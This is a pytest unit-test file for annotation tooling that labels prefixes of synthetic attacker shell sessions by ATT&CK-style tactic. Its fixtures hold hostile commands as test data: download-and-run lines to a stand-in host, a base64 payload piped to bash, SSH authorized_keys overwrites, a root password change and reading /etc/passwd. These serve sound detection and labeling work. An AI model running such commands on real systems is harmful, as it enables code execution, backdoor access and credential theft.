"""UNIT tests for the prefix ground-truth annotation tooling (scripts/prefix_gt/{gt,cli}.py).

Synthetic sessions only: no dataset, no model, and no real annotation. The two "annotation passes" built here are
mechanical test fixtures generated from the synthetic work items; they exercise validation, merging and review and
are never written to the repository. Tests that run the sampler need numpy and skip with a reason without it.
Real-data checks of the committed preparation are in tests/integration/test_prefix_gt_real.py; the consistency of
the committed artifacts with each other is checked at the end of this file (no dataset needed).
"""
import argparse
import base64
import hashlib
import json
import re
import shutil
import subprocess
from collections import Counter, defaultdict
from pathlib import Path

import pytest

from ai_core.sessions.fullsession import build_full_session, raw_session_string
from scripts.prefix_gt import cli, gt

ROOT = Path(__file__).resolve().parents[2]
REAL_OUT = ROOT / "data/annotations/phase10_prefix_ground_truth"
REAL_GUIDELINE = REAL_OUT / "ANNOTATION_GUIDELINES.md"


def make_ds(rows):
    """rows: (session_id, [commands], labels)."""
    return {"session_id": [str(r[0]) for r in rows], "raw": [raw_session_string(r[1]) for r in rows],
            "labels": [tuple(sorted(r[2])) for r in rows]}


def b64(text):
    return base64.b64encode(text.encode()).decode()


# ---- sampling ---------------------------------------------------------------------------------------------
def test_eligibility_and_exclusion_reasons():
    long_amb = [f"cmd{i} a;b" if i == 0 else f"cmd{i}" for i in range(201)]
    ds = make_ds([(1, ["uname -a", "w"], ["Discovery"]), (2, ["echo a;b", "w"], ["Impact"]),
                  (3, [f"c{i}" for i in range(201)], ["Discovery"]), (4, ["  "], ["Harmless"]), (5, long_amb, ["Impact"])])
    assert gt.eligible(ds, 0) == (True, "")
    assert gt.eligible(ds, 1) == (False, "ambiguous_boundaries")
    assert gt.eligible(ds, 2) == (False, "too_long")
    assert gt.eligible(ds, 3) == (False, "no_commands")
    assert gt.exclusion_reasons(ds, 4) == ["ambiguous_boundaries", "too_long"]       # every rule, for reporting
    assert gt.exclusion_reasons(ds, 0) == []


def _sampling_pool():
    rows = []
    sid = 1
    def add(cmds, labels):
        nonlocal sid
        rows.append((sid, cmds, labels)); sid += 1
    for name in ("alpha", "beta", "gamma"):                                    # eligible Impact, distinct campaigns
        add([f"{name}x", "reboot"], ["Impact"])
    add(["echo a;b", "reboot"], ["Impact"])                                     # ambiguous: never sampled
    for arg in "abcdef":                                                        # six Other sessions, ONE campaign
        add([f"nc -{arg}", "ls"], ["Other"])
    add(["telnetx", "ls"], ["Other"]); add(["ncatx", "ls"], ["Other"])
    for i in range(8):
        add([f"harm{chr(97 + i)}"], ["Harmless"])
    add(["uname -a", "w"], ["Discovery"]); add(["uname -a", "w"], ["Discovery"])   # identical texts
    add([f"long{chr(97 + i % 26)}{chr(97 + i // 26)}" for i in range(30)], ["Execution"])
    for i in range(30):
        add([f"cmd{chr(97 + i % 26)}{chr(97 + i // 26)}", "ls"], ["Discovery"] if i % 2 else ["Discovery", "Persistence"])
    return make_ds(rows)


def test_quota_sampling_takes_every_eligible_impact_respects_cap_and_unique_texts():
    pytest.importorskip("numpy")
    ds = _sampling_pool()
    rows = list(range(len(ds["raw"])))
    chosen = gt.select_sessions(ds, rows, set(), seed=7, per_split=20)
    assert len(chosen) == 20
    impact = [r for r in rows if "Impact" in ds["labels"][r]]
    assert all(r in chosen for r in impact if gt.eligible(ds, r)[0])           # every eligible Impact session
    assert all(r not in chosen for r in rows if not gt.eligible(ds, r)[0])     # ambiguous one never
    camps = Counter(gt.campaign_key(gt.split_commands(ds["raw"][r])) for r in chosen)
    assert max(camps.values()) <= gt.SAMPLING["campaign_cap"]
    texts = [build_full_session(gt.split_commands(ds["raw"][r])) for r in chosen]
    assert len(texts) == len(set(texts))
    assert all(chosen[r][0] == "rare_label:Impact" for r in impact if r in chosen)
    assert gt.select_sessions(ds, rows, set(), seed=7, per_split=20) == chosen  # deterministic
    assert gt.select_sessions(ds, list(reversed(rows)), set(), seed=7, per_split=20) == chosen  # input order irrelevant


def test_shared_text_set_prevents_the_same_text_in_both_splits():
    pytest.importorskip("numpy")
    ds = make_ds([(1, ["alphax", "reboot"], ["Impact"]), (2, ["alphax", "reboot"], ["Impact"]),
                  (3, ["betax", "reboot"], ["Impact"])])
    taken = set()
    val = gt.select_sessions(ds, [0], set(), 1, 1, taken)
    test = gt.select_sessions(ds, [1, 2], set(), 2, 2, taken)
    assert list(val) == [0] and 1 not in test and 2 in test


def test_supplementary_list_holds_only_excluded_impact_sessions():
    ds = make_ds([(10, ["echo a;b", "reboot"], ["Impact"]), (11, ["uname", "reboot"], ["Impact"]),
                  (12, ["echo a;b"], ["Discovery"]), (13, ["kill x;y"], ["Impact", "Execution"])])
    split = {"train": [], "val": [0, 1, 2], "test": [3]}
    sup = gt.supplementary_records(ds, split, primary_ids=["11"])
    assert [(s["session_id"], s["split"]) for s in sup] == [("13", "test"), ("10", "val")]
    assert all(s["primary_metrics"] is False and s["work_item"] is False and s["in_primary_sample"] is False for s in sup)
    assert all("ambiguous_boundaries" in s["exclusion_reasons"] for s in sup)


def test_annotation_keys_are_deterministic_opaque_and_order_free():
    pytest.importorskip("numpy")
    k1 = gt.assign_keys([5, 9, 1, 30], 3)
    assert gt.assign_keys([30, 1, 9, 5], 3) == k1
    assert sorted(k1.values()) == ["K001", "K002", "K003", "K004"]
    assert all(re.fullmatch(r"K\d{3}", v) for v in k1.values())


# ---- prefix generation ------------------------------------------------------------------------------------
CMDS11 = ["uname -a", "cat /proc/cpuinfo", "   ", "crontab -l", "chmod +x ./a", "./a", "w", "free -m", "ls", "top",
          "which ls", "nproc"]                                                  # 11 counted commands


def test_prefix_records_are_cumulative_and_match_the_training_text():
    ds = make_ds([(1, CMDS11, ["Discovery"])])
    rec = gt.build_session_records(ds, 0)
    assert rec["n_commands"] == 11
    plens = [p["prefix_length"] for p in rec["prefixes"]]
    assert plens == ["1", "2", "3", "5", "10", "full"]                        # 15 unavailable, never padded
    cmds = gt.split_commands(ds["raw"][0])
    prev = ""
    for p in rec["prefixes"]:
        seg = cmds if p["prefix_length"] == "full" else gt.prefix_segments(cmds, p["k"])
        assert p["cumulative_command_text"] == build_full_session(seg)
        assert p["text_fingerprint"] == gt.fingerprint(p["cumulative_command_text"])
        assert p["cumulative_command_text"].startswith(prev)
        prev = p["cumulative_command_text"]
    p3 = next(p for p in rec["prefixes"] if p["k"] == 3)
    assert p3["command_end_segment"] == 3                                     # whitespace segment kept, not counted
    full = rec["prefixes"][-1]
    assert full["same_as_checkpoint"] is None and full["k"] == 11
    assert [c["i"] for c in rec["commands"]] == [1, 2, None, 3, 4, 5, 6, 7, 8, 9, 10, 11]


def test_short_session_full_prefix_coincides_with_its_checkpoint():
    ds = make_ds([(1, ["uname", "w", "ls"], ["Discovery"])])
    rec = gt.build_session_records(ds, 0)
    assert [p["prefix_length"] for p in rec["prefixes"]] == ["1", "2", "3", "full"]
    assert rec["prefixes"][-1]["same_as_checkpoint"] == "3"
    assert rec["prefixes"][2]["is_full_session"] is True
    assert gt.prefix_segments(gt.split_commands(ds["raw"][0]), 4) is None
    with pytest.raises(ValueError):
        gt.split_commands("uname ; w")                                        # malformed raw session


# ---- blinding and work items ------------------------------------------------------------------------------
def test_work_items_are_blinded_and_faithful():
    blob = "Q" * 500
    payload = "uname -a\nwhoami"
    cmds = ["cd /tmp", f"echo {b64(payload)} | base64 --decode | bash", f"echo {blob} > x", "   ", "ls"]
    ds = make_ds([(4242, cmds, ["Execution", "Discovery"])])
    rec = gt.build_session_records(ds, 0)
    table = gt.PayloadTable()
    w = gt.work_item("K007", rec, table)
    assert set(w) == gt.WORK_ITEM_KEYS and all(set(c) <= gt.WORK_COMMAND_KEYS for c in w["commands"])
    text = json.dumps(w)
    assert "4242" not in text and "Execution" not in text and "Discovery" not in text
    assert [c["i"] for c in w["commands"]] == [1, 2, 3, 4]                    # whitespace segment dropped
    assert w["checkpoints"] == [1, 2, 3, 4]
    assert w["commands"][1]["decoded_payload"] == "P001"
    assert table.annotator_rows()[0]["text"] == gt.decoded_view(cmds[1])
    assert "<<BLOB B001: 500 chars>>" in w["commands"][2]["raw"] and blob not in text
    blob_text = {r["id"]: r["text"] for r in table.private_rows()}
    assert [gt.expand_display(c["raw"], blob_text) for c in w["commands"]] == [c for c in cmds if c.strip()]
    preview = next(r for r in table.annotator_rows() if r["kind"] == "encoded_blob")
    assert len(preview["preview"]) == gt.BLOB_PREVIEW_CHARS and "text" not in preview


def test_payload_table_deduplicates_across_items():
    t = gt.PayloadTable()
    assert t.payload_id("a") == "P001" and t.payload_id("b") == "P002" and t.payload_id("a") == "P001"
    tok = "Z" * 300
    assert t.display_raw(f"x {tok}") == t.display_raw(f"y {tok}").replace("y", "x", 1)


# ---- sanitization -----------------------------------------------------------------------------------------
def test_sanitization_detects_urls_ips_blobs_verbatim_copies_and_secret_tokens():
    cmd = "abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGH"
    assert "url" in gt.sanitization_problems("fetched from http://example.invalid/x")
    assert "ipv4" in gt.sanitization_problems("connects to 192.0.2.10")
    assert "long_encoded_token" in gt.sanitization_problems("payload dGhpcyBpcyBhIHRlc3Qgb2YgYmFzZTY0IGVuY29kaW5nMTIz")
    assert "verbatim_command_text" in gt.sanitization_problems(f"it ran {cmd[5:29]} here", [cmd])   # any offset
    assert "verbatim_command_text" not in gt.sanitization_problems(f"it ran {cmd[5:28]} here", [cmd])  # 23 chars
    secret_cmd = 'echo "root:Xk9pQ2rT7v" | chpasswd'
    assert "secret_like_token" in gt.sanitization_problems("password set to Xk9pQ2rT7v.", [secret_cmd])


def test_sanitization_allows_ordinary_rationale():
    ok = [
        "command 3 runs uname (DIS-01); dataset maps chmod to Execution, ATT&CK lists T1222.002",
        "the decoded payload P003 adds a cron entry under /var/spool; see /proc/cpuinfo",
        "label combination Defense Evasion+Discovery+Execution",
        "sha256 " + hashlib.sha256(b"x").hexdigest(),
    ]
    cmds = ["uname -a", "uname -m x86_64", "cat /proc/cpuinfo"]
    for text in ok:
        assert gt.sanitization_problems(text, cmds) == [], text


# ---- guideline evidence detectors (training-split counts) ----------------------------------------------
@pytest.mark.parametrize("statement,form", [
    ('cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAA k" >> .ssh/authorized_keys && chmod -R go= ~/.ssh', "key_write"),
    ("echo k | tee -a ~/.ssh/authorized_keys", "key_write"),
    ("ssh-keygen -f ~/.ssh/id_rsa", "key_write"),
    ("cp /tmp/k ~/.ssh/authorized_keys", "key_write"),
    ("curl -o ~/.ssh/authorized_keys http://example.invalid/k", "key_write"),
    ("rm -rf ~/.ssh", "delete"),
    ("mkdir -p ~/.ssh", "prepare"),
    ("LC_ALL=C mkdir -p ~/.ssh", "prepare"),
    ("chmod 700 ~/.ssh", "prepare"),
    ("chattr -ia ~/.ssh/authorized_keys", "prepare"),
    ("cat ~/.ssh/authorized_keys", "inspect"),
    ("cat ~/.ssh/authorized_keys > /tmp/k", "inspect"),
    ("ls -la ~/.ssh", "inspect"),
    ("cd ~/.ssh", "inspect"),
    ("grep key ~/.ssh/authorized_keys", "inspect"),
    ("wget -q http://example.invalid/img/.ssh/x", "remote_path"),
    ("uname -a", None),
])
def test_ssh_form_distinguishes_writing_deleting_preparing_and_inspecting(statement, form):
    assert gt.ssh_form(statement) == form


def test_strongest_form_crontab_downloads_and_scp_detectors():
    assert gt.strongest_ssh_form(["inspect", None, "prepare"]) == "prepare"
    assert gt.strongest_ssh_form([None]) is None
    assert gt.crontab_use(["crontab -l"]) == "listing_only"
    assert gt.crontab_use(["crontab -l | grep x", "uname"]) == "listing_only"
    assert gt.crontab_use(["(crontab -l; echo x) | crontab -"]) == "edits_or_other"
    assert gt.crontab_use(["crontab -r"]) == "edits_or_other"
    assert gt.crontab_use(["cat /etc/crontab"]) is None                       # a path, not the command
    assert gt.download_use(["curl -O http://example.invalid/a"], "curl") == {"piped_to_shell": False, "other_execution": False}
    assert gt.download_use(["wget http://example.invalid/a && chmod +x a && ./a"], "wget")["other_execution"] is True
    assert gt.download_use(["curl -s http://example.invalid/a | sh"], "curl")["piped_to_shell"] is True
    assert gt.download_use(["uname"], "wget") is None
    assert gt.SCP_SINK.search("scp -t /tmp/") and gt.SCP_SINK.search("scp -qt /tmp")
    assert not gt.SCP_SINK.search("scp -f /etc/passwd") and not gt.SCP_SINK.search("scp file host:/tmp")
    payload = "crontab -l\nuname -a"
    assert gt.statements(f"echo {b64(payload)} | base64 --decode | bash")[1:] == ["crontab -l", " uname -a"]


def test_guideline_evidence_counts_on_a_known_training_fixture():
    ds = make_ds([
        (1, ["uname -a", "crontab -l"], ["Discovery", "Persistence"]),
        (2, ["wget http://example.invalid/a", "chmod +x a", "./a"], ["Execution"]),
        (3, ["scp -t /tmp/"], ["Harmless"]),
        (4, ["mkdir -p ~/.ssh", "crontab -l"], ["Persistence"]),
        (5, ["cat ~/.ssh/authorized_keys"], ["Discovery"]),
        (6, ["curl -O http://example.invalid/b"], ["Execution"]),
        (7, ["scp -t /tmp/", "chmod +x x", "./x"], ["Execution"]),
        (8, ["crontab -l", "passwd"], ["Persistence"]),
    ])
    ev = gt.guideline_evidence(ds, range(8))
    s = ev["ssh_key_store_by_strongest_form"]
    assert (s["prepare"]["sessions"], s["prepare"]["with_label"]) == (1, 1)
    assert (s["inspect"]["sessions"], s["inspect"]["with_label"]) == (1, 0)
    c = ev["crontab"]["listing_only"]
    assert (c["sessions"], c["with_label"]) == (3, 3)
    iso = c["without_other_persistence_indicator"]                            # session 4 (.ssh) and 8 (passwd) excluded
    assert (iso["sessions"], iso["with_label"]) == (1, 1)
    d = ev["downloads_execution"]
    assert d["wget"]["all"]["sessions"] == 1 and d["wget"]["not_piped_no_other_execution"]["sessions"] == 0
    assert d["curl"]["not_piped_no_other_execution"] == {"sessions": 1, "with_label": 1, "share": 1.0}
    h = ev["scp_sink_harmless"]
    assert h["single_command"]["with_label"] == 1 and h["multi_command"] == {"sessions": 1, "with_label": 0, "share": 0.0}
    assert h["multi_command_with_scp_as_command_1"] == 1
    assert ev["cited"]["HAR-01 all"] == "1/2" and ev["cited"]["PER-03 prepare"] == "1/1"
    assert ev["training_sessions"] == 8


# ---- guideline mapping table ------------------------------------------------------------------------------
def test_mapping_table_parser_handles_escaped_pipes_cross_references_and_errors():
    text = "\n".join([
        "| ID | Behaviour | Label(s) and strength | Source | Notes |",
        "|---|---|---|---|---|",
        "| DEF-03 | `cat .s \\|\\| cp /bin/echo .s` | Defense Evasion — confirmed | x | y |",
        "| EXE-09 | miner | Execution — suspicious (plus IMP-03) | x | |",
        "| DEF-05 | logs | Defense Evasion — suspicious; Impact — suspicious | x | |",
    ])
    t = gt.parse_mapping_table(text)
    assert t == {"DEF-03": {"Defense Evasion": "confirmed"}, "EXE-09": {"Execution": "suspicious"},
                 "DEF-05": {"Defense Evasion": "suspicious", "Impact": "suspicious"}}
    with pytest.raises(ValueError):
        gt.parse_mapping_table(text + "\n| DEF-03 | again | Discovery — confirmed | x | |")
    with pytest.raises(ValueError):
        gt.parse_mapping_table("| DIS-99 | x | Discovery | x | |")


def test_the_v1_guideline_table_pins_the_requested_clarifications():
    t = gt.load_mapping_table(REAL_GUIDELINE)
    assert len(t) == 51
    assert t["PER-02"] == {"Persistence": "confirmed"}          # creating/adding/replacing/deleting keys
    assert t["PER-03"] == {"Persistence": "suspicious"}         # preparing the key store only
    assert t["DIS-15"] == {"Discovery": "suspicious"}           # SSH inspection is Discovery, never Persistence
    assert t["EXE-07"] == {"Execution": "suspicious"}           # curl download: kept suspicious
    assert t["HAR-01"] == {"Harmless": "suspicious"}            # scp -t: dataset convention, mixed evidence
    assert t["PER-01"] == {"Persistence": "suspicious"}         # cron listing only (owner decision D-078)
    assert t["PER-09"] == {"Persistence": "confirmed"}          # installing/editing/removing cron jobs: not downgraded
    assert gt.CRON_LISTING_MAPPING == "PER-01"
    assert all(set(v) <= set(gt.LABELS) for v in t.values())
    rows = {l.split("|")[1].strip(): l for l in REAL_GUIDELINE.read_text(encoding="utf-8").splitlines()
            if re.match(r"\| [A-Z]{3}-\d{2} \|", l)}
    assert "ftpget" not in rows["EXE-07"]                       # ftpget keeps its previous treatment (no label, §7)
    g = REAL_GUIDELINE.read_text(encoding="utf-8")
    assert "| `wget`, `tftp` or `ftpget` downloads not run within the prefix" in g


# ---- annotation validation --------------------------------------------------------------------------------
MAPPING = {"DIS-01": {"Discovery": "confirmed"}, "EXE-03": {"Execution": "confirmed"},
           "EXE-07": {"Execution": "suspicious"}, "PER-03": {"Persistence": "suspicious"},
           "HAR-01": {"Harmless": "suspicious"}, "PER-01": {"Persistence": "suspicious"},
           "PER-05": {"Persistence": "confirmed"}, "PER-09": {"Persistence": "confirmed"}}
ITEM = {"item_key": "K001", "n_commands": 4, "checkpoints": [1, 2, 3, 4],
        "commands": [{"i": 1, "raw": "cd /tmp"}, {"i": 2, "raw": "uname -a"},
                     {"i": 3, "raw": "curl -O http://example.invalid/a"}, {"i": 4, "raw": "chmod +x a"}]}
RULES = {"uname": [("Discovery", "confirmed", "DIS-01")], "chmod": [("Execution", "confirmed", "EXE-03")],
         "curl": [("Execution", "suspicious", "EXE-07")], "scp -t": [("Harmless", "suspicious", "HAR-01")],
         "mkdir -p ~/.ssh": [("Persistence", "suspicious", "PER-03")], "crontab -l": [("Persistence", "suspicious", "PER-01")],
         "passwd": [("Persistence", "confirmed", "PER-05")], "crontab -r": [("Persistence", "confirmed", "PER-09")]}


def evidence_for(item, rules=RULES, drop=()):
    ev = {}
    for c in item["commands"]:
        for prefix, labs in rules.items():
            if c["raw"].startswith(prefix):
                labs = [x for x in labs if (c["i"], x[0]) not in drop]
                if labs:
                    ev[c["i"]] = labs
    return ev


def make_annotation(item, evidence, pass_name="A"):
    """A mechanically consistent pass output for synthetic tests (not an annotation of real data)."""
    ce = [{"i": i, "labels": [{"label": l, "strength": s, "mapping_id": m, "technique": "T0000",
                               "rationale": f"command {i} matches {m}"} for l, s, m in labs]}
          for i, labs in sorted(evidence.items())]
    prefixes = []
    for k in item["checkpoints"]:
        support, cmds_for, mid = {}, defaultdict(list), {}
        for i, labs in sorted(evidence.items()):
            if i <= k:
                for l, s, m in labs:
                    support[l] = gt._stronger(support.get(l), s)
                    cmds_for[l].append(i)
                    mid.setdefault(l, m)
        labels = [{"label": l, "strength": support[l], "evidence_commands": cmds_for[l], "mapping_id": mid[l],
                   "rationale": f"commands {cmds_for[l]} support it"} for l in sorted(support)]
        pers = {m for i, labs in evidence.items() if i <= k for l, s, m in labs if l == "Persistence"}
        status = gt.expected_status(support, bool(pers) and pers == {gt.CRON_LISTING_MAPPING})
        prefixes.append({"k": k, "labels": labels, "status": status,
                         "confidence": "high" if status == "LABELED" else "medium",
                         "reasoning": f"commands 1 to {k} considered"})
    return {"item_key": item["item_key"], "annotator_pass": pass_name, "guideline_version": gt.GUIDELINE_VERSION,
            "files_read": list(gt.ANNOTATOR_READABLE), "command_evidence": ce, "prefixes": prefixes}


def _errs(ann, item=ITEM, raw=()):
    return gt.validate_pass_output(ann, item, MAPPING, raw)


def test_a_consistent_annotation_validates():
    ann = make_annotation(ITEM, evidence_for(ITEM))
    assert _errs(ann, raw=[c["raw"] for c in ITEM["commands"]]) == []
    k4 = ann["prefixes"][-1]
    assert {e["label"]: e["strength"] for e in k4["labels"]} == {"Discovery": "confirmed", "Execution": "confirmed"}
    assert ann["prefixes"][0]["status"] == "INSUFFICIENT_EVIDENCE"


def test_lookahead_is_rejected():
    ann = make_annotation(ITEM, evidence_for(ITEM))
    k2 = ann["prefixes"][1]
    k2["labels"].append({"label": "Execution", "strength": "confirmed", "evidence_commands": [4], "mapping_id": "EXE-03",
                         "rationale": "later chmod"})
    k2["status"] = "LABELED"
    errs = " ".join(_errs(ann))
    assert "outside the prefix (1..2)" in errs and "!= command evidence within prefix" in errs


def test_structural_errors_are_reported():
    good = make_annotation(ITEM, evidence_for(ITEM))
    cases = []
    a = json.loads(json.dumps(good)); a["prefixes"][1]["status"] = "INSUFFICIENT_EVIDENCE"; cases.append((a, "inconsistent with labels"))
    a = json.loads(json.dumps(good)); a["command_evidence"][0]["labels"][0]["label"] = "Recon"; cases.append((a, "outside the seven-label schema"))
    a = json.loads(json.dumps(good)); a["command_evidence"][0]["labels"][0]["strength"] = "certain"; cases.append((a, "bad strength"))
    a = json.loads(json.dumps(good)); a["prefixes"].pop(); cases.append((a, "missing checkpoint annotations [4]"))
    a = json.loads(json.dumps(good)); a["prefixes"].append(dict(a["prefixes"][0])); cases.append((a, "repeated annotation record"))
    a = json.loads(json.dumps(good)); a["command_evidence"].append({"i": 9, "labels": []}); cases.append((a, "non-existent command 9"))
    a = json.loads(json.dumps(good)); a["prefixes"][0]["confidence"] = "sure"; cases.append((a, "bad confidence"))
    a = json.loads(json.dumps(good)); a["prefixes"].append({**a["prefixes"][0], "k": 7}); cases.append((a, "checkpoint that does not exist"))
    for ann, needle in cases:
        assert needle in " ".join(_errs(ann)), needle
    assert _errs({**good, "item_key": "K999"}) == ["K001: item_key mismatch"]


def test_mapping_rows_fix_the_strength_and_label():
    good = make_annotation(ITEM, evidence_for(ITEM))
    a = json.loads(json.dumps(good))
    e = a["command_evidence"][1]["labels"][0]                                 # command 3, EXE-07
    e["strength"] = "confirmed"
    assert "EXE-07 gives Execution strength 'suspicious'" in " ".join(_errs(a))
    a = json.loads(json.dumps(good)); a["command_evidence"][0]["labels"][0]["mapping_id"] = "DIS-99"
    assert "unknown mapping_id 'DIS-99'" in " ".join(_errs(a))
    a = json.loads(json.dumps(good)); a["command_evidence"][0]["labels"][0]["mapping_id"] = "EXE-03"
    assert "does not support Discovery" in " ".join(_errs(a))
    unlisted = make_annotation(ITEM, {2: [("Discovery", "confirmed", "UNLISTED")]})
    assert "UNLISTED behaviour can only be 'suspicious'" in " ".join(_errs(unlisted))


def test_prefix_strength_is_the_strongest_evidence_and_evidence_commands_must_carry_the_label():
    ann = make_annotation(ITEM, evidence_for(ITEM))
    k4 = ann["prefixes"][-1]
    exe = next(e for e in k4["labels"] if e["label"] == "Execution")
    exe["strength"] = "suspicious"                                            # command 4 (EXE-03) is confirmed
    k4["status"] = "LABELED"
    assert "strongest evidence in 1..4 is 'confirmed'" in " ".join(_errs(ann))
    ann = make_annotation(ITEM, evidence_for(ITEM))
    disc = next(e for e in ann["prefixes"][-1]["labels"] if e["label"] == "Discovery")
    disc["evidence_commands"] = [2, 3]
    assert "cites command 3, which has no Discovery command evidence" in " ".join(_errs(ann))


def test_blinding_version_and_sanitization_are_enforced():
    good = make_annotation(ITEM, evidence_for(ITEM))
    assert "blinding breach" in " ".join(_errs({**good, "files_read": ["ANNOTATION_GUIDELINES.md", "private/key_map.json"]}))
    assert "files_read must list" in " ".join(_errs({**good, "files_read": []}))
    assert "is not the current" in " ".join(_errs({**good, "guideline_version": "1.0-draft"}))
    assert "annotator_pass must be" in " ".join(_errs({**good, "annotator_pass": "C"}))
    raw = [c["raw"] for c in ITEM["commands"]]
    a = json.loads(json.dumps(good)); a["prefixes"][2]["reasoning"] = "downloads from http://example.invalid/a"
    assert "raw attacker content ['url'" in " ".join(_errs(a, raw=raw))
    a = json.loads(json.dumps(good)); a["command_evidence"][1]["labels"][0]["rationale"] = "curl -O http://example.inv"
    assert "raw attacker content" in " ".join(_errs(a, raw=raw))
    a = json.loads(json.dumps(good)); a["prefixes"][0]["reasoning"] = ""
    assert "empty rationale/reasoning" in " ".join(_errs(a))


CRON_ITEM = {"item_key": "K002", "n_commands": 3, "checkpoints": [1, 2, 3],
             "commands": [{"i": 1, "raw": "uname -a"}, {"i": 2, "raw": "crontab -l"}, {"i": 3, "raw": "passwd"}]}


def test_cron_listing_alone_makes_the_prefix_suspicious_only_without_downgrading_other_persistence():
    ann = make_annotation(CRON_ITEM, evidence_for(CRON_ITEM))
    assert _errs(ann, CRON_ITEM) == []
    st = {p["k"]: p["status"] for p in ann["prefixes"]}
    assert st == {1: "LABELED", 2: "SUSPICIOUS_ONLY", 3: "LABELED"}            # k=2 despite confirmed Discovery
    k2 = {e["label"]: e["strength"] for e in ann["prefixes"][1]["labels"]}
    k3 = {e["label"]: e["strength"] for e in ann["prefixes"][2]["labels"]}
    assert k2 == {"Discovery": "confirmed", "Persistence": "suspicious"}
    assert k3 == {"Discovery": "confirmed", "Persistence": "confirmed"}        # passwd (PER-05) keeps its strength
    assert gt.persistence_only_from_cron_listing(ann, 2) and not gt.persistence_only_from_cron_listing(ann, 3)
    bad = json.loads(json.dumps(ann)); bad["prefixes"][1]["status"] = "LABELED"
    assert "status LABELED inconsistent" in " ".join(_errs(bad, CRON_ITEM))
    bad = json.loads(json.dumps(ann)); bad["command_evidence"][1]["labels"][0]["strength"] = "confirmed"
    assert "always 'suspicious' (D-078)" in " ".join(_errs(bad, CRON_ITEM))
    # another suspicious Persistence mapping alongside the listing: the listing is no longer the only evidence
    other = make_annotation(CRON_ITEM, {1: [("Discovery", "confirmed", "DIS-01")], 2: [("Persistence", "suspicious", "PER-01")],
                                        3: [("Persistence", "suspicious", "PER-03")]})
    assert {p["k"]: p["status"] for p in other["prefixes"]}[3] == "LABELED"
    assert gt.expected_status({"Persistence": "confirmed"}, True) == "SUSPICIOUS_ONLY"
    assert gt.expected_status({"Discovery": "confirmed"}, True) == "LABELED"     # rule needs Persistence present


def test_merge_flags_cron_only_persistence_for_mandatory_review():
    a = _p({"Discovery": "confirmed", "Persistence": "suspicious"}, "SUSPICIOUS_ONLY")
    m = gt.merge_prefix(a, a, True, True)
    assert m["annotation_status"] == "SUSPICIOUS_ONLY" and m["mandatory_review"] == gt.MANDATORY_REVIEW_CRON
    assert m["prefix_labels"] == ["Discovery", "Persistence"]
    c = _p({"Discovery": "confirmed", "Persistence": "confirmed"}, "LABELED")
    m = gt.merge_prefix(c, c, False, False)                                     # separate confirmed Persistence
    assert m["annotation_status"] == "LABELED" and m["mandatory_review"] == ""
    m = gt.merge_prefix(a, c, True, False)                                      # passes differ: conservative
    assert m["annotation_status"] == "SUSPICIOUS_ONLY" and m["mandatory_review"] == gt.MANDATORY_REVIEW_CRON
    assert m["strength_disagreement_labels"] == ["Persistence"] and m["confidence"] == "low"


def test_flagged_prefix_is_not_ground_truth_until_a_human_accepts_or_corrects_it():
    r = _row(proposed_labels="Discovery|Persistence", proposed_status="SUSPICIOUS_ONLY",
             mandatory_review=gt.MANDATORY_REVIEW_CRON, review_decision="")
    assert gt.reviewed_ground_truth(r) is None
    for d in ("ambiguous", "needs_further_review"):
        assert gt.reviewed_ground_truth({**r, "review_decision": d}) is None
    assert gt.reviewed_ground_truth({**r, "review_decision": "accept"}) == ["Discovery", "Persistence"]
    assert gt.reviewed_ground_truth({**r, "review_decision": "correct", "reviewed_labels": "Discovery"}) == ["Discovery"]


# ---- merging and disagreement preservation ----------------------------------------------------------------
def _p(labels, status, conf="high"):
    return {"labels": [{"label": l, "strength": s} for l, s in labels.items()], "status": status, "confidence": conf}


def test_merge_agreement_strength_disagreement_and_label_disagreement():
    m = gt.merge_prefix(_p({"Discovery": "confirmed"}, "LABELED"), _p({"Discovery": "confirmed"}, "LABELED"))
    assert m["annotation_status"] == "LABELED" and m["prefix_labels"] == ["Discovery"] and m["confidence"] == "high"
    m = gt.merge_prefix(_p({"Discovery": "confirmed"}, "LABELED"), _p({"Discovery": "suspicious"}, "SUSPICIOUS_ONLY", "medium"))
    assert m["annotation_status"] == "SUSPICIOUS_ONLY" and m["strength_disagreement_labels"] == ["Discovery"]
    assert m["prefix_label_strengths"] == {"Discovery": "suspicious"} and m["confidence"] == "low"
    m = gt.merge_prefix(_p({"Discovery": "confirmed", "Execution": "suspicious"}, "LABELED"),
                        _p({"Discovery": "confirmed"}, "LABELED"))
    assert m["annotation_status"] == "DISAGREEMENT" and m["disagreement_labels"] == ["Execution"]
    assert m["prefix_labels"] == [] and m["prefix_label_strengths"] == {}       # no proposal on a disagreement
    assert m["agreed_labels"] == ["Discovery"]                                  # informational only
    assert m["pass_a_labels"] == {"Discovery": "confirmed", "Execution": "suspicious"}
    assert m["pass_b_labels"] == {"Discovery": "confirmed"} and m["confidence"] == "low"
    m = gt.merge_prefix(_p({}, "INSUFFICIENT_EVIDENCE"), _p({}, "INSUFFICIENT_EVIDENCE"))
    assert m["annotation_status"] == "INSUFFICIENT_EVIDENCE" and m["prefix_labels"] == []
    m = gt.merge_prefix(_p({}, "INSUFFICIENT_EVIDENCE"), None)
    assert m["annotation_status"] == "DISAGREEMENT"                             # a missing judgement is not agreement


def test_ai_pass_agreement_kappa_on_a_known_fixture():
    pairs = [({"Discovery": "c"}, {"Discovery": "c"}), ({}, {}), ({"Discovery": "c"}, {}), ({}, {})]
    out = gt.label_agreement(pairs)
    d = out["per_label"]["Discovery"]
    assert d["observed_agreement"] == 0.75 and d["pass_a_positive"] == 2 and d["pass_b_positive"] == 1
    assert abs(d["cohen_kappa"] - 0.5) < 1e-12                               # po .75, pe .5
    assert "not human agreement" in out["kind"] and out["exact_label_set_agreement"] == 0.75


# ---- review rows -----------------------------------------------------------------------------------------
def _row(**kw):
    r = {"annotation_id": "1:3", "session_id": "1", "proposed_labels": "Discovery", "proposed_status": "LABELED",
         "review_decision": "accept", "reviewed_labels": "", "reviewer": "R. Reviewer", "review_date": "2026-11-09",
         "review_notes": "checked"}
    r.update(kw)
    return r


def test_review_row_validation_and_ground_truth_semantics():
    assert gt.validate_review_row(_row()) == [] and gt.reviewed_ground_truth(_row()) == ["Discovery"]
    assert gt.validate_review_row(_row(review_decision="")) == [] and gt.reviewed_ground_truth(_row(review_decision="")) is None
    dis = _row(proposed_labels="", proposed_status="DISAGREEMENT")
    assert "no proposal to accept" in " ".join(gt.validate_review_row(dis)) and gt.reviewed_ground_truth(dis) is None
